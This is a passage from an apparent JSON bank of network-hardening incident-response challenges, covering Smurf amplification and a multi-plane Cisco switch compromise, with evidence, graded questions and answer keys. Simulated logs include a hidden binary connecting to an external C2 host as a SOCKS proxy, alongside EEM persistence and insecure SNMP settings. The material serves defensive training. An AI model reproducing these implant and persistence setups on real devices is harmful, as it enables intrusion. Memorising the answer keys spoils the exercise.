        "Always verify `show boot` and Cisco image signatures (`show software authenticity`) before reloading compromised switches."
      ],
      "mitreTechniques": [
        "T1542 - Pre-OS Boot",
        "T1136.001 - Create Account: Local Account"
      ],
      "references": [
        {
          "title": "Cisco IOS-XE Software Image Signature Verification & Trust Anchor",
          "identifier": "CISCO-IMAGE-SIG"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ndh-09",
    "incidentId": "INC-ACA-NDH-09",
    "topicSlug": "network-device-hardening",
    "orderInTopic": 9,
    "title": "IP Directed Broadcast & Missing uRPF Enabling Campus Smurf Reflection",
    "difficulty": "Hard",
    "severity": "High",
    "environment": "Campus Distribution Router (Layer 3 SVI Boundary)",
    "estimatedMinutes": 20,
    "tags": [
      "directed-broadcast",
      "urpf",
      "spoofing",
      "ddos-amplification"
    ],
    "learningObjectives": [
      "Recognize how `ip directed-broadcast` converts unicast router-destined packets into L2 subnet-wide floods",
      "Identify missing Unicast Reverse Path Forwarding (uRPF) on edge/access gateways allowing source IP spoofing",
      "Disable directed-broadcast, proxy-arp, and enable strict/loose uRPF safely"
    ],
    "briefing": "Upstream ISP security notified you that your campus prefix is sourcing 40x amplified ICMP Echo Reply DDoS traffic targeting an external host. Strangely, endpoint EDR reports none of the 200 workstations in the campus lab VLAN (10.50.50.0/24) initiated outbound pings.",
    "objective": "Correlate the router SVI configuration, ISP abuse flow sample, internal interface capture, and ARP/ICMP statistics to uncover how external spoofed packets amplified across your internal LAN.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "rtr-campus-01 Interface Config (Gi0/0 & Vlan50)",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "rtr-campus-01",
        "content": "interface GigabitEthernet0/0\n description ISP Peering\n ip address 198.51.100.18 255.255.255.252\n!\ninterface Vlan50\n description Workstation Lab (200 hosts)\n ip address 10.50.50.1 255.255.255.0\n ip directed-broadcast\n ip proxy-arp"
      },
      {
        "id": "ev-2",
        "label": "ISP Abuse Telemetry Sample",
        "category": "Network Flow Log",
        "formatHint": "syslog",
        "sourceDevice": "isp-scrub-01",
        "timezone": "UTC",
        "content": "2026-12-11T15:10:01Z OUTBOUND_FLOOD src=10.50.50.2..201 -> dst=192.0.2.80 proto=ICMP type=0 (Echo Reply) rate=18,400 pps"
      },
      {
        "id": "ev-3",
        "label": "rtr-campus-01 Edge Packet Capture (Gi0/0 Inbound)",
        "category": "PCAP Summary",
        "formatHint": "pcap",
        "sourceDevice": "tap-edge-02",
        "content": "Frame 301: Src=192.0.2.80 -> Dst=10.50.50.255 | Proto=ICMP Echo Request (Type 8)\nFrame 302 (VLAN 50 Egress from rtr-campus-01): Src=192.0.2.80 -> L2 Dst=ff:ff:ff:ff:ff:ff (Broadcast!) IP Dst=10.50.50.255\nFrame 303..502: 200 hosts in 10.50.50.0/24 reply with ICMP Echo Reply -> 192.0.2.80"
      },
      {
        "id": "ev-4",
        "label": "rtr-campus-01 CEF & Interface Counters",
        "category": "Device Telemetry",
        "formatHint": "text",
        "sourceDevice": "rtr-campus-01",
        "content": "Vlan50: 46,120 directed broadcasts forwarded to Ethernet broadcast MAC ff:ff:ff:ff:ff:ff\nuRPF drops on Gi0/0: 0 (feature disabled); rtr-campus-01 accepted inbound packets with external/spoofed source or un-ACLed private dst 10.50.50.255."
      },
      {
        "id": "ev-5",
        "label": "Access VLAN Topology & Routing Table Check",
        "category": "Routing Telemetry",
        "formatHint": "text",
        "sourceDevice": "rtr-campus-01",
        "content": "BGP/Static Edge Note: 192.0.2.80 routes OUT via Gi0/0 (so uRPF check on VLAN 50 vs Gi0/0 catches asymmetric/spoofed sources when deployed on customer/edge links).\nGi0/0 Ingress ACL: permit icmp any any (no RFC 1918 or subnet-broadcast deny entries configured)"
      }
    ],
    "topology": {
      "summary": "Campus border router rtr-campus-01 connects upstream ISP transit to internal campus VLAN 50.",
      "nodes": [
        {
          "id": "isp",
          "label": "Upstream Peering Host 192.0.2.80",
          "type": "cloud",
          "ipOrCidr": "192.0.2.80",
          "zone": "External",
          "evidenceIds": [
            "ev-2",
            "ev-3"
          ]
        },
        {
          "id": "rtr",
          "label": "rtr-campus-01",
          "type": "router",
          "ipOrCidr": "198.51.100.18",
          "zone": "Border",
          "evidenceIds": [
            "ev-1",
            "ev-4",
            "ev-5"
          ]
        },
        {
          "id": "vlan50",
          "label": "Workstation Lab (200 hosts)",
          "type": "segment",
          "ipOrCidr": "10.50.50.0/24",
          "zone": "VLAN 50",
          "evidenceIds": [
            "ev-1",
            "ev-3"
          ]
        }
      ],
      "links": [
        {
          "from": "isp",
          "to": "rtr",
          "label": "Gi0/0 WAN Ingress",
          "protocol": "ICMP Type 8"
        },
        {
          "from": "rtr",
          "to": "vlan50",
          "label": "Vlan50 Broadcast ff:ff:ff:ff:ff:ff",
          "protocol": "ICMP/Broadcast"
        }
      ]
    },
    "hints": [
      "Check the LAN SVI configuration in ev-1: a broadcast-forwarding directive translates packets aimed at 10.50.50.255 into Layer 2 broadcasts (`ff:ff:ff:ff:ff:ff`), hitting all 200 hosts simultaneously.",
      "Spoofed packets carrying victim IP 192.0.2.80 forced all 200 hosts to send ICMP Echo Replies back to 192.0.2.80 (classic Smurf amplification).",
      "Fix both `no ip directed-broadcast` (and `no ip proxy-arp`) on Vlan50, AND harden edge ingress with RFC 1918 blocking + uRPF on access/LAN interfaces."
    ],
    "investigationFields": [
      {
        "id": "amplified_interface",
        "label": "Interface Turning Unicast into L2 Broadcast Flood",
        "prompt": "Which router interface had `ip directed-broadcast` enabled?",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "if-vlan50",
            "label": "Vlan50"
          },
          {
            "id": "if-gi0-0",
            "label": "GigabitEthernet0/0"
          },
          {
            "id": "if-loopback0",
            "label": "Loopback0"
          },
          {
            "id": "if-vlan10",
            "label": "Vlan10"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "victim_ip",
        "label": "Spoofed Victim Reflection Target IP",
        "prompt": "Select the external victim IP receiving the amplified Echo Replies.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "vic-192-0-2-80",
            "label": "192.0.2.80"
          },
          {
            "id": "vic-198-51-100-18",
            "label": "198.51.100.18"
          },
          {
            "id": "vic-10-50-50-255",
            "label": "10.50.50.255"
          },
          {
            "id": "vic-10-50-50-1",
            "label": "10.50.50.1"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "dangerous_directive",
        "label": "IOS-XE Remediation Command on Vlan50",
        "prompt": "Select the interface command on Vlan50 to stop forwarding subnet directed broadcasts as L2 broadcasts.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "cmd-no-directed-bcast",
            "label": "no ip directed-broadcast"
          },
          {
            "id": "cmd-ip-directed-bcast",
            "label": "ip directed-broadcast"
          },
          {
            "id": "cmd-no-ip-cef",
            "label": "no ip cef"
          },
          {
            "id": "cmd-ip-proxy-arp",
            "label": "ip proxy-arp"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "hardening_suite",
        "label": "Complete Border & SVI Hardening Controls",
        "prompt": "Select all controls needed to eliminate Smurf amplification and spoofing.",
        "type": "multi_select",
        "weight": 35,
        "required": true,
        "options": [
          {
            "id": "disable_directed_bcast",
            "label": "Disable directed-broadcast forwarding and `no ip proxy-arp` on the affected SVI and all campus SVIs"
          },
          {
            "id": "enable_urpf_lan",
            "label": "Enable strict uRPF (`ip verify unicast source reachable-via rx`) on single-homed LAN/Vlan interfaces"
          },
          {
            "id": "filter_rfc1918_edge",
            "label": "Block inbound traffic targeting private/RFC1918 addresses (e.g., 10.50.50.255) on WAN Gi0/0 ingress ACL"
          },
          {
            "id": "enable_directed_bcast_all",
            "label": "Enable `ip directed-broadcast` globally across all core interfaces"
          },
          {
            "id": "allow_spoofed_icmp",
            "label": "Permit spoofed external source IPs outbound from campus VLANs"
          }
        ],
        "expectedSelectionCount": 3
      }
    ],
    "gradingRules": [
      {
        "fieldId": "amplified_interface",
        "canonicalAnswer": "if-vlan50",
        "optionExplanations": {
          "if-vlan50": "The interface config shows `ip directed-broadcast` configured on `Vlan50` (`10.50.50.0/24`), converting unicast packets to `10.50.50.255` into L2 broadcasts.",
          "if-gi0-0": "`GigabitEthernet0/0` is the WAN ingress interface receiving spoofed packets, not the SVI performing L2 broadcast expansion.",
          "if-loopback0": "`Loopback0` is not a multi-host broadcast LAN interface.",
          "if-vlan10": "`Vlan10` is not present in the `rtr-campus-01` Smurf amplification evidence."
        },
        "missedGuidance": "Identify the SVI containing `ip directed-broadcast` in ev-1."
      },
      {
        "fieldId": "victim_ip",
        "canonicalAnswer": "vic-192-0-2-80",
        "optionExplanations": {
          "vic-192-0-2-80": "Both ISP abuse telemetry and the Gi0/0 capture show spoofed ICMP Echo Requests sourcing from victim IP `192.0.2.80`, causing all VLAN 50 hosts to flood `192.0.2.80` with Echo Replies.",
          "vic-198-51-100-18": "`198.51.100.18` is the router WAN interface IP on `Gi0/0`, not the external victim.",
          "vic-10-50-50-255": "`10.50.50.255` is the internal subnet broadcast destination used as the amplifier, not the victim receiving replies.",
          "vic-10-50-50-1": "`10.50.50.1` is the `Vlan50` gateway SVI IP."
        },
        "missedGuidance": "Read the destination IP of Echo Replies in ev-2 and spoofed Src in ev-3."
      },
      {
        "fieldId": "dangerous_directive",
        "canonicalAnswer": "cmd-no-directed-bcast",
        "optionExplanations": {
          "cmd-no-directed-bcast": "`no ip directed-broadcast` (RFC 2644 default) prevents the router from exploding unicast packets to `10.50.50.255` into Ethernet broadcast frames.",
          "cmd-ip-directed-bcast": "`ip directed-broadcast` is the exact misconfiguration enabling Smurf amplification.",
          "cmd-no-ip-cef": "Disabling CEF degrades forwarding performance and does not stop directed-broadcast translation.",
          "cmd-ip-proxy-arp": "Enabling `ip proxy-arp` widens Layer 2 exposure rather than blocking directed broadcasts."
        },
        "missedGuidance": "Re-examine the evidence artifacts to determine the exact vendor configuration directive required to safely remediate this condition."
      },
      {
        "fieldId": "hardening_suite",
        "canonicalAnswer": [
          "disable_directed_bcast",
          "enable_urpf_lan",
          "filter_rfc1918_edge"
        ],
        "optionExplanations": {
          "disable_directed_bcast": "Disabling directed broadcasts and proxy-ARP across campus SVIs eliminates L2 broadcast reflection.",
          "enable_urpf_lan": "Strict uRPF on single-homed LAN interfaces enforces BCP 38 anti-spoofing.",
          "filter_rfc1918_edge": "Blocking inbound packets destined for RFC1918 subnets on WAN `Gi0/0` stops external attackers from reaching `10.50.50.255`.",
          "enable_directed_bcast_all": "Enabling directed broadcasts everywhere turns every campus VLAN into a Smurf amplifier.",
          "allow_spoofed_icmp": "Allowing spoofed source IPs undermines BCP 38 anti-spoofing defenses."
        },
        "missedGuidance": "Disable directed-broadcast & proxy-arp, enforce uRPF on access interfaces, and block external->RFC1918 ingress."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "amplified_interface": "if-vlan50",
        "victim_ip": "vic-192-0-2-80",
        "dangerous_directive": "cmd-no-directed-bcast",
        "hardening_suite": [
          "disable_directed_bcast",
          "enable_urpf_lan",
          "filter_rfc1918_edge"
        ]
      },
      "incidentSummary": "Enabling `ip directed-broadcast` on Vlan50 alongside missing WAN RFC 1918 ingress filters let spoofed ICMP Echo Requests from 192.0.2.80 hit 10.50.50.255 as L2 broadcasts, turning 200 internal workstations into a Smurf DDoS reflector.",
      "rootCause": "By RFC 2644, `ip directed-broadcast` must be disabled by default because it translates targeted subnet broadcast addresses into Ethernet broadcast frames (`ff:ff:ff:ff:ff:ff`).",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "Interface Config",
          "finding": "Vlan50 enables `ip directed-broadcast` and `ip proxy-arp`; Gi0/0 lacks uRPF/anti-spoof filtering.",
          "supportsConclusion": "Enables subnet-wide packet amplification."
        },
        {
          "artifactId": "ev-3",
          "artifactLabel": "Packet Capture",
          "finding": "Single packet to 10.50.50.255 turned into ff:ff:ff:ff:ff:ff broadcast generating 200 replies to 192.0.2.80.",
          "supportsConclusion": "Classic Smurf amplification signature."
        }
      ],
      "stepByStepWalkthrough": [
        "Inspect ev-3 capture: one inbound ICMP Type 8 became 200 outbound ICMP Type 0 replies.",
        "Locate `ip directed-broadcast` on Vlan50 in ev-1 and 46,120 directed broadcasts in ev-4.",
        "Configure `no ip directed-broadcast`, `no ip proxy-arp`, WAN ingress RFC 1918 filtering, and strict uRPF on LAN SVIs."
      ],
      "containmentSteps": [
        "Apply `no ip directed-broadcast` on Vlan50 immediately."
      ],
      "remediationSteps": [
        "Disable directed-broadcast and proxy-arp across all router SVIs.",
        "Implement BCP 38 anti-spoofing (edge ACLs + uRPF `rx` on single-homed LANs, `any` on multi-homed WAN peering if asymmetric)."
      ],
      "verificationSteps": [
        "Send an external ICMP probe toward 10.50.50.255 and confirm 0 broadcasts forwarded in `show interfaces Vlan50`."
      ],
      "keyTakeaways": [
        "Disable `ip directed-broadcast` and `ip proxy-arp` on modern router interfaces unless strictly required with a specific ACL.",
        "Remember strict uRPF (`rx`) breaks asymmetric multi-homed links—deploy strict uRPF on access edges and BCP 38 ACLs/loose uRPF (`any`) on WAN edges."
      ],
      "mitreTechniques": [
        "T1498.002 - Network Denial of Service: Reflection Amplification"
      ],
      "references": [
        {
          "title": "RFC 2644 / BCP 38 — Changing the Default for Directed Broadcasts & Ingress Filtering",
          "identifier": "RFC-2644"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ndh-10",
    "incidentId": "INC-ACA-NDH-10",
    "topicSlug": "network-device-hardening",
    "orderInTopic": 10,
    "title": "Multi-Plane Switch Compromise: Covert App-Hosting Tunnel, SNMPv3 Downgrade & EEM Persistence",
    "difficulty": "Expert",
    "severity": "Critical",
    "environment": "Data Center Core Switch (Cisco IOS-XE App-Hosting & Control Plane)",
    "estimatedMinutes": 30,
    "tags": [
      "app-hosting",
      "snmpv3-hardening",
      "eem-persistence",
      "control-plane-hardening"
    ],
    "learningObjectives": [
      "Investigate modern IOS-XE application-hosting abuse running covert outbound tunnels from switch management planes",
      "Spot SNMPv3 security-level downgrades alongside hidden `line vty 5 15` backdoors",
      "Separate benign telemetry noise from multi-plane control/management compromise and design complete eradication"
    ],
    "briefing": "Threat hunting detected encrypted outbound beacons leaving core switch `sw-core-09` (10.255.0.9) on TCP/443 toward an external host—even though the switch itself holds no active client SSH/HTTPS sessions. At the same time, SNMP compliance flagged a sudden security-level downgrade on management monitoring.",
    "objective": "Correlate all 8 artifacts—including app-hosting stats, VTY line splits, SNMPv3 group definitions, EEM hooks, NAT/VRF virtual port forwarding, NetFlow logs, and NTP sync logs—to uncover every hidden implant and restore full device integrity.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "sw-core-09 Management & Line Split Config",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "sw-core-09",
        "content": "iox\ninterface VirtualPortGroup0\n ip address 192.168.250.1 255.255.255.0\n ip nat inside\n!\nline vty 0 4\n access-class MGMT_ACL in\n transport input ssh\nline vty 5 15\n transport input telnet ssh\n login local"
      },
      {
        "id": "ev-2",
        "label": "sw-core-09 App-Hosting & Guestshell Status",
        "category": "Device Telemetry",
        "formatHint": "table",
        "sourceDevice": "sw-core-09",
        "content": "App id     | State   | IP Address     | Resource Profile\nguestshell | RUNNING | 192.168.250.2  | CPU: 25% Mem: 256MB (VirtualPortGroup0)"
      },
      {
        "id": "ev-3",
        "label": "Guestshell Linux Container Process List (`guestshell run ps aux`)",
        "category": "Host Telemetry",
        "formatHint": "syslog",
        "sourceDevice": "sw-core-09",
        "timezone": "UTC",
        "content": "root 142 1.2 0.8 /usr/sbin/sshd -p 2222\nroot 189 4.5 1.4 /tmp/.kworker_sync --connect 198.51.100.188:443 --socks-proxy 10.255.0.0/16"
      },
      {
        "id": "ev-4",
        "label": "sw-core-09 SNMPv3 & EEM Configuration",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "sw-core-09",
        "content": "snmp-server group NMS_GRP v3 noauth read READ_ALL\nsnmp-server user nms_ro NMS_GRP v3\n! Previous baseline required: v3 priv with SHA-256 auth & AES-128 priv + access 99\n!\nevent manager applet GS_WATCHDOG\n event timer watchdog time 300\n action 1.0 cli command \"enable\"\n action 2.0 cli command \"guestshell enable\""
      },
      {
        "id": "ev-5",
        "label": "Perimeter NetFlow & Egress Telemetry",
        "category": "Network Flow Log",
        "formatHint": "syslog",
        "sourceDevice": "fw-edge-01",
        "timezone": "UTC",
        "content": "2026-12-12T05:10:02Z NAT-XLATE: 192.168.250.2:41902 -> Global 10.255.0.9:41902 -> Dst 198.51.100.188:443 proto=tcp (bytes=14200912)\n2026-12-12T05:11:00Z PERMIT UDP 10.255.0.9:123 -> 10.10.1.123:123 (Scheduled NTP Stratum-2 poll)"
      },
      {
        "id": "ev-6",
        "label": "Management Plane PCAP Summary (SNMPv3 Polling)",
        "category": "PCAP Summary",
        "formatHint": "pcap",
        "sourceDevice": "tap-mgmt-03",
        "content": "Frame 501: 10.255.8.40:59102 -> 10.255.0.9:161 SNMPv3 GetBulk securityModel=USM securityLevel=noAuthNoPriv(1) msgUserName=\"nms_ro\"\n  Result: Full ARP table and routing tables returned over UDP/161 without authentication or encryption."
      },
      {
        "id": "ev-7",
        "label": "sw-core-09 VTY & Auth Audit Log",
        "category": "Device Logs",
        "formatHint": "syslog",
        "sourceDevice": "sw-core-09",
        "timezone": "UTC",
        "content": "2026-12-12T04:50:11Z sw-core-09 %SEC_LOGIN-5-LOGIN_SUCCESS: [user: ops_temp] [Source: 10.255.8.40] [vty7] [port: 23]"
      },
      {
        "id": "ev-8",
        "label": "Enterprise Infrastructure Hardening Baseline",
        "category": "Architecture Standard",
        "formatHint": "text",
        "sourceDevice": "cmdb-sec",
        "content": "1. App-Hosting (`iox` / `guestshell`) is prohibited on core switches unless explicitly change-approved.\n2. ALL VTY ranges (`0 15`) must identically enforce `transport input ssh` and `access-class MGMT_ACL in`.\n3. SNMPv3 MUST enforce `priv` (`authPriv` SHA/AES) with an NMS-only ACL; `noauth` is forbidden."
      }
    ],
    "topology": {
      "summary": "Core switch sw-core-09 bridges management VLAN access, SNMP monitoring, and external egress via perimeter firewall.",
      "nodes": [
        {
          "id": "pivot",
          "label": "Internal Host 10.255.8.40",
          "type": "endpoint",
          "ipOrCidr": "10.255.8.40",
          "zone": "Mgmt Segment",
          "evidenceIds": [
            "ev-6",
            "ev-7"
          ]
        },
        {
          "id": "sw",
          "label": "sw-core-09 (10.255.0.9)",
          "type": "switch",
          "ipOrCidr": "10.255.0.9",
          "zone": "DC Core",
          "evidenceIds": [
            "ev-1",
            "ev-2",
            "ev-4",
            "ev-5",
            "ev-7"
          ]
        },
        {
          "id": "gs",
          "label": "guestshell container",
          "type": "server",
          "ipOrCidr": "192.168.250.2",
          "zone": "VirtualPortGroup0",
          "evidenceIds": [
            "ev-2",
            "ev-3",
            "ev-5"
          ]
        },
        {
          "id": "ext",
          "label": "External Endpoint 198.51.100.188",
          "type": "cloud",
          "ipOrCidr": "198.51.100.188",
          "zone": "External",
          "evidenceIds": [
            "ev-3",
            "ev-5"
          ]
        }
      ],
      "links": [
        {
          "from": "pivot",
          "to": "sw",
          "label": "vty 7 Telnet + SNMPv3 noauth",
          "protocol": "TCP/23,UDP/161"
        },
        {
          "from": "sw",
          "to": "gs",
          "label": "VirtualPortGroup0",
          "protocol": "NAT Inside"
        },
        {
          "from": "gs",
          "to": "ext",
          "label": "TCP/443 Outbound Egress",
          "protocol": "TCP/443"
        }
      ]
    },
    "hints": [
      "Layer 1 (VTY Split): Look at `line vty 0 4` vs `line vty 5 15` in ev-1 and vty7 Telnet in ev-7. Attackers hid in lines 5–15 because NetOps only secured lines 0–4!",
      "Layer 2 (App-Hosting C2): Check ev-2, ev-3, and ev-5: `iox` + `guestshell` (192.168.250.2) is running `/tmp/.kworker_sync` outbound to `198.51.100.188:443` while EEM `GS_WATCHDOG` keeps restarting it.",
      "Layer 3 (SNMPv3 Downgrade): Check ev-4 & ev-6: `NMS_GRP` was changed from `priv` (`authPriv`) to `noauth` (`noAuthNoPriv`) without an ACL."
    ],
    "investigationFields": [
      {
        "id": "c2_external_ip",
        "label": "External C2 Destination Reached from Guestshell",
        "prompt": "Identify the external IPv4 address receiving outbound traffic from `/tmp/.kworker_sync`.",
        "type": "single_select",
        "weight": 15,
        "required": true,
        "options": [
          {
            "id": "c2-198-51-100-188",
            "label": "198.51.100.188"
          },
          {
            "id": "c2-192-168-250-2",
            "label": "192.168.250.2"
          },
          {
            "id": "c2-10-10-1-123",
            "label": "10.10.1.123"
          },
          {
            "id": "c2-10-255-8-40",
            "label": "10.255.8.40"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "implant_subsystem",
        "label": "IOS-XE Subsystem Hosting the Hidden Linux Binary",
        "prompt": "Which IOS-XE application-hosting feature/container hosted `.kworker_sync` at 192.168.250.2?",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "sub-guestshell",
            "label": "guestshell"
          },
          {
            "id": "sub-rommon",
            "label": "ROMMON"
          },
          {
            "id": "sub-netconf",
            "label": "NETCONF-YANG"
          },
          {
            "id": "sub-cef",
            "label": "Cisco Express Forwarding (CEF)"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "vty_gap",
        "label": "Misconfigured VTY Line Range Bypassing MGMT_ACL",
        "prompt": "Why did Telnet from 10.255.8.40 succeed despite `line vty 0 4` enforcing SSH and MGMT_ACL?",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "gap-vty-5-15",
            "label": "line vty 5 15 lacked access-class MGMT_ACL in and permitted telnet transport"
          },
          {
            "id": "gap-acl-permit-any",
            "label": "MGMT_ACL contained an explicit permit any statement at line 1"
          },
          {
            "id": "gap-ssh-fallback",
            "label": "IOS-XE automatically falls back to Telnet when 5 SSH sessions are idle"
          },
          {
            "id": "gap-ntp-bypass",
            "label": "NTP traffic on port 123 bypassed VTY line access-class filtering"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "snmp_downgrade",
        "label": "Insecure SNMPv3 Security Level Configured",
        "prompt": "Which downgraded SNMPv3 group security level exposed ARP/routing MIBs without authentication or encryption?",
        "type": "single_select",
        "weight": 15,
        "required": true,
        "options": [
          {
            "id": "lvl-noauth",
            "label": "noauth (noAuthNoPriv)"
          },
          {
            "id": "lvl-priv",
            "label": "priv (authPriv)"
          },
          {
            "id": "lvl-auth",
            "label": "auth (authNoPriv)"
          },
          {
            "id": "lvl-aes256",
            "label": "priv aes 256"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "eradication_plan",
        "label": "Complete Multi-Plane Hardening & Eradication Plan",
        "prompt": "Select all required eradication steps aligned with the Enterprise Infrastructure Hardening Baseline.",
        "type": "multi_select",
        "weight": 30,
        "required": true,
        "options": [
          {
            "id": "kill_eem_guestshell",
            "label": "Remove EEM GS_WATCHDOG, destroy the rogue app-hosting container, and run `no iox`"
          },
          {
            "id": "unify_vty_0_15",
            "label": "Apply `transport input ssh` and `access-class MGMT_ACL in` uniformly across ALL lines (`line vty 0 15`)"
          },
          {
            "id": "restore_snmpv3_priv",
            "label": "Rebuild SNMPv3 group NMS_GRP with `v3 priv access 99` (SHA-256 + AES-128) and rotate user keys"
          },
          {
            "id": "contain_pivot_and_c2",
            "label": "Block the external C2 destination, isolate 10.255.8.40, and disable/rotate `ops_temp`"
          },
          {
            "id": "block_ntp_123",
            "label": "Focus on blocking legitimate NTP server 10.10.1.123:123"
          }
        ],
        "expectedSelectionCount": 4
      }
    ],
    "gradingRules": [
      {
        "fieldId": "c2_external_ip",
        "canonicalAnswer": "c2-198-51-100-188",
        "optionExplanations": {
          "c2-198-51-100-188": "Perimeter NetFlow and Guestshell process telemetry show `.kworker_sync` beaconing outbound over HTTPS (`tcp/443`) to external C2 `198.51.100.188`.",
          "c2-192-168-250-2": "`192.168.250.2` is the internal VirtualPortGroup NAT IP of the Guestshell container itself.",
          "c2-10-10-1-123": "`10.10.1.123` is the legitimate internal NTP server.",
          "c2-10-255-8-40": "`10.255.8.40` is the internal pivot host that logged in via Telnet on VTY 5..15, not the external C2."
        },
        "missedGuidance": "Read the `--connect` target IP in ev-3 and NAT flow in ev-5."
      },
      {
        "fieldId": "implant_subsystem",
        "canonicalAnswer": "sub-guestshell",
        "optionExplanations": {
          "sub-guestshell": "The app-hosting status and `guestshell run ps aux` output directly show `/tmp/.kworker_sync` running inside IOS-XE `guestshell`.",
          "sub-rommon": "ROMMON is the low-level bootloader, not a Linux container running `.kworker_sync` at `192.168.250.2`.",
          "sub-netconf": "NETCONF-YANG is a configuration API, not the Linux app-hosting container hosting the binary.",
          "sub-cef": "CEF is the Layer 3 packet forwarding engine, not an application container."
        },
        "missedGuidance": "Identify the IOS-XE Linux container subsystem in ev-2 and ev-3."
      },
      {
        "fieldId": "vty_gap",
        "canonicalAnswer": "gap-vty-5-15",
        "optionExplanations": {
          "gap-vty-5-15": "The split VTY configuration hardened `line vty 0 4` but left `line vty 5 15` open to Telnet with no `access-class MGMT_ACL in`.",
          "gap-acl-permit-any": "`MGMT_ACL` properly restricted management hosts; the flaw was that it was never applied to lines 5 through 15.",
          "gap-ssh-fallback": "IOS-XE never silently downgrades SSH lines to Telnet; the session landed on an unhardened VTY line (5..15).",
          "gap-ntp-bypass": "NTP UDP/123 is completely unrelated to VTY Telnet login handling."
        },
        "missedGuidance": "Compare `line vty 0 4` against `line vty 5 15` in ev-1 and `[vty7] [port: 23]` in ev-7."
      },
      {
        "fieldId": "snmp_downgrade",
        "canonicalAnswer": "lvl-noauth",
        "optionExplanations": {
          "lvl-noauth": "`NMS_GRP` was downgraded to `v3 noauth`, transmitting SNMPv3 packets with neither cryptographic authentication nor payload encryption.",
          "lvl-priv": "`priv` (`authPriv`) enforces both authentication and encryption, which is the secure baseline target.",
          "lvl-auth": "`auth` (`authNoPriv`) still authenticates packets, whereas `sw-core-09` was downgraded all the way to `noauth`.",
          "lvl-aes256": "AES-256 privacy encrypts MIB payloads and was not the downgraded setting configured on `NMS_GRP`."
        },
        "missedGuidance": "Read `snmp-server group NMS_GRP v3 ...` in ev-4 and `securityLevel=` in ev-6."
      },
      {
        "fieldId": "eradication_plan",
        "canonicalAnswer": [
          "kill_eem_guestshell",
          "unify_vty_0_15",
          "restore_snmpv3_priv",
          "contain_pivot_and_c2"
        ],
        "optionExplanations": {
          "kill_eem_guestshell": "Deleting `GS_WATCHDOG` before destroying Guestshell and disabling `iox` eradicates the Linux implant and its persistence.",
          "unify_vty_0_15": "Applying uniform SSH-only and `MGMT_ACL` controls across all VTY lines `0 15` closes the split-line Telnet gap.",
          "restore_snmpv3_priv": "Restoring `v3 priv` with ACL 99 and rotating keys restores authenticated, encrypted SNMP management.",
          "contain_pivot_and_c2": "Blocking `198.51.100.188`, isolating `10.255.8.40`, and rotating `ops_temp` cuts off C2 and internal pivot access.",
          "block_ntp_123": "`10.10.1.123` is a legitimate NTP peer and blocking it degrades log timestamp accuracy without addressing the compromise."
        },
        "missedGuidance": "Eradicate EEM+guestshell/iox, unify VTY 0 15 SSH+ACL, restore SNMPv3 priv+ACL, and contain 10.255.8.40 & 198.51.100.188."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "c2_external_ip": "c2-198-51-100-188",
        "implant_subsystem": "sub-guestshell",
        "vty_gap": "gap-vty-5-15",
        "snmp_downgrade": "lvl-noauth",
        "eradication_plan": [
          "kill_eem_guestshell",
          "unify_vty_0_15",
          "restore_snmpv3_priv",
          "contain_pivot_and_c2"
        ]
      },
      "incidentSummary": "An attacker logged in via Telnet on unguarded `line vty 5 15` (`vty7`) from 10.255.8.40, downgraded SNMPv3 `NMS_GRP` to `noauth`, and used IOS-XE `guestshell` + EEM `GS_WATCHDOG` to sustain a SOCKS proxy toward 198.51.100.188:443.",
      "rootCause": "Three plane-hardening gaps combined: (1) split VTY configuration left `line vty 5 15` open to Telnet without an ACL; (2) unmonitored `iox`/`guestshell` + NAT VirtualPortGroup0 enabled a stealth Linux container; (3) EEM + SNMPv3 `noauth` maintained persistence and passive data harvesting.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "Line Split Config",
          "finding": "vty 0 4 enforces SSH + MGMT_ACL, whereas vty 5 15 permits Telnet with no ACL.",
          "supportsConclusion": "Explains vty7 Telnet access in ev-7."
        },
        {
          "artifactId": "ev-3",
          "artifactLabel": "Guestshell Processes",
          "finding": "/tmp/.kworker_sync runs SOCKS proxy connecting to 198.51.100.188:443.",
          "supportsConclusion": "Reveals hidden network-appliance C2 implant."
        },
        {
          "artifactId": "ev-4",
          "artifactLabel": "SNMP & EEM Config",
          "finding": "NMS_GRP set to `v3 noauth`; GS_WATCHDOG re-enables guestshell every 300s.",
          "supportsConclusion": "Shows persistence & MIB exposure."
        }
      ],
      "stepByStepWalkthrough": [
        "Rule out 10.10.1.123:123 in ev-5 as benign NTP sync.",
        "Trace NAT flow from VirtualPortGroup0 192.168.250.2 -> 198.51.100.188:443 (ev-5, ev-2) into `guestshell` `/tmp/.kworker_sync` (ev-3).",
        "Trace entry via un-ACL’d `line vty 5 15` (ev-1, ev-7) and notice EEM `GS_WATCHDOG` + SNMPv3 `noauth` (ev-4, ev-6).",
        "Remove EEM first -> destroy guestshell & `no iox` -> unify `line vty 0 15` -> restore SNMPv3 `priv` with ACL 99."
      ],
      "containmentSteps": [
        "Block 198.51.100.188 at perimeter, remove EEM `GS_WATCHDOG`, destroy `guestshell`, and isolate 10.255.8.40."
      ],
      "remediationSteps": [
